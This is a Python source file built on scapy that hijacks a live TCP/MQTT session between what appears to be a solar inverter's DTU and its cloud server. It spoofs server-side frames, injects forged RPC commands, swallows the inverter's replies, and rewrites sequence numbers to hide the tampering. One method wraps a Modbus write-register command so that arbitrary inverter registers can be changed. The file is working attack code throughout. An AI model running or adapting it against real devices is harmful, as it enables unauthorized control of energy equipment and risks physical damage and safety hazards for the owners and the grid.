import base64
import json
import random
import string
import time
from typing import Optional
from scapy.all import Ether, IP, TCP, Raw  # type: ignore

def _modbus_crc16(data: bytes) -> bytes:
    crc = 0xFFFF
    for byte in data:
        crc ^= byte
        for _ in range(8):
            crc = (crc >> 1) ^ 0xA001 if crc & 1 else crc >> 1
    return crc.to_bytes(2, "little")

def _encode_mqtt_remaining_length(length: int) -> bytes:
    rl_bytes = bytearray()
    x = length
    while True:
        d = x % 128
        x //= 128
        if x > 0:
            d |= 0x80
        rl_bytes.append(d)
        if x == 0:
            break
    return bytes(rl_bytes)

class MqttTcpInjector:
    def __init__(self) -> None:
        self.active = False
        self.inv_ip: Optional[str] = None
        self.inv_port: Optional[int] = None
        self.srv_ip: Optional[str] = None
        self.srv_port: Optional[int] = None
        self.dtu_id: Optional[str] = None

        self.raw_srv_seq = 0
        self.raw_srv_ack = 0
        self.srv_to_inv_offset = 0
        self.inv_to_srv_offset = 0

        self.last_inject_ts = 0.0
        self.injected_tokens: set[str] = set()

    def reset(self) -> None:
        self.active = False
        self.srv_to_inv_offset = 0
        self.inv_to_srv_offset = 0
        self.injected_tokens.clear()

    def learn_dtu_from_topic(self, topic: Optional[str]) -> None:
        if not topic or self.dtu_id:
            return
        parts = topic.split("/")
        if len(parts) >= 2 and parts[0] == "dtu" and parts[1]:
            self.dtu_id = parts[1]

    def is_our_rpc_reply(self, topic: Optional[str], payload: Optional[bytes]) -> bool:
        if not topic or not payload or not topic.endswith("/dev_rpc_reply"):
            return False
        try:
            start = payload.find(b"{")
            if start < 0:
                return False
            data = json.loads(payload[start:].decode("utf-8"))
            token = data.get("t")
            if token in self.injected_tokens:
                self.injected_tokens.remove(token)
                return True
        except Exception:
            pass
        return False

    def observe_server_packet(self, pkt) -> None:
        ip, tcp = pkt[IP], pkt[TCP]
        flags = int(tcp.flags)
        if flags & 0x05:
            self.reset()
            return

        payload_len = len(bytes(tcp[Raw].load)) if Raw in tcp else 0
        self.inv_ip, self.inv_port = ip.dst, int(tcp.dport)
        self.srv_ip, self.srv_port = ip.src, int(tcp.sport)
        self.raw_srv_seq = int(tcp.seq) + payload_len
        self.raw_srv_ack = int(tcp.ack)
        self.active = True

        if self.srv_to_inv_offset != 0 or self.inv_to_srv_offset != 0:
            tcp.seq = (int(tcp.seq) + self.srv_to_inv_offset) & 0xFFFFFFFF
            if flags & 0x10:
                tcp.ack = (int(tcp.ack) + self.inv_to_srv_offset) & 0xFFFFFFFF
            del ip.chksum
            del tcp.chksum

    def observe_inverter_packet(self, pkt, absorb_reply: bool = False):
        ip, tcp = pkt[IP], pkt[TCP]
        flags = int(tcp.flags)
        if flags & 0x05:
            self.reset()
            return True, None

        payload_len = len(bytes(tcp[Raw].load)) if Raw in tcp else 0

        if absorb_reply and payload_len > 0:
            self.inv_to_srv_offset += payload_len
            ack_pkt = (
                Ether(dst=pkt[Ether].src)
                / IP(src=ip.dst, dst=ip.src)
                / TCP(
                    sport=int(tcp.dport),
                    dport=int(tcp.sport),
                    flags="A",
                    seq=(self.raw_srv_seq + self.srv_to_inv_offset) & 0xFFFFFFFF,
                    ack=(int(tcp.seq) + payload_len) & 0xFFFFFFFF,
                )
            )
            return False, ack_pkt

        if self.srv_to_inv_offset != 0 or self.inv_to_srv_offset != 0:
            tcp.seq = (int(tcp.seq) - self.inv_to_srv_offset) & 0xFFFFFFFF
            if flags & 0x10:
                tcp.ack = (int(tcp.ack) - self.srv_to_inv_offset) & 0xFFFFFFFF
            del ip.chksum
            del tcp.chksum

        return True, None

    def _wrap_rpc_frame(self, cmd: dict, inv_mac: str):
        if len(self.injected_tokens) > 16:
            self.injected_tokens.clear()
        token = cmd["t"]
        self.injected_tokens.add(token)

        topic = f"dtu/{self.dtu_id}/sub/service/dev_rpc".encode("utf-8")
        body = b"\x00" + json.dumps(cmd, separators=(",", ":")).encode("utf-8")
        rem_len = 2 + len(topic) + len(body)
        mqtt_pkt = b"\x30" + _encode_mqtt_remaining_length(rem_len) + len(topic).to_bytes(2, "big") + topic + body

        seq_to_send = (self.raw_srv_seq + self.srv_to_inv_offset) & 0xFFFFFFFF
        ack_to_send = (self.raw_srv_ack + self.inv_to_srv_offset) & 0xFFFFFFFF

        frame = (
            Ether(dst=inv_mac)
            / IP(src=self.srv_ip, dst=self.inv_ip)
            / TCP(sport=self.srv_port, dport=self.inv_port, flags="PA", seq=seq_to_send, ack=ack_to_send)
            / Raw(load=mqtt_pkt)
        )
        self.srv_to_inv_offset += len(mqtt_pkt)
        return frame, token

    def build_injected_frame(self, inv_mac: Optional[str], rtr_mac: Optional[str]):
        if not self.active or not self.dtu_id or not inv_mac or not rtr_mac:
            return None

        token = "".join(random.choices(string.ascii_letters + string.digits, k=8))
        sender = "".join(random.choices(string.ascii_letters + string.digits, k=9))
        cmd = {
            "c": 5,
            "t": token,
            "s": sender,
            "i": 513,
            "b": {"cns": ["PS4Z", "Sgx0", "zsui"], "rp": 3000, "rt": 180000, "sc": 1},
        }
        self.last_inject_ts = time.time()
        return self._wrap_rpc_frame(cmd, inv_mac)

    def build_fc06_frame(self, register: int, value: int, inv_mac: Optional[str], rtr_mac: Optional[str]):
        if not self.active or not self.dtu_id or not inv_mac or not rtr_mac:
            return None

        raw_req = b"\x05\x06" + register.to_bytes(2, "big") + value.to_bytes(2, "big")
        modbus_frame = raw_req + _modbus_crc16(raw_req)
        ci_b64 = base64.b64encode(modbus_frame).decode("ascii")

        token = "".join(random.choices(string.ascii_letters + string.digits, k=8))
        sender = "".join(random.choices(string.ascii_letters + string.digits, k=9))
        cmd = {
            "c": 5,
            "t": token,
            "s": sender,
            "i": 503,
            "b": {"ci": ci_b64, "no": 0, "rs": 0},
        }
        return self._wrap_rpc_frame(cmd, inv_mac)

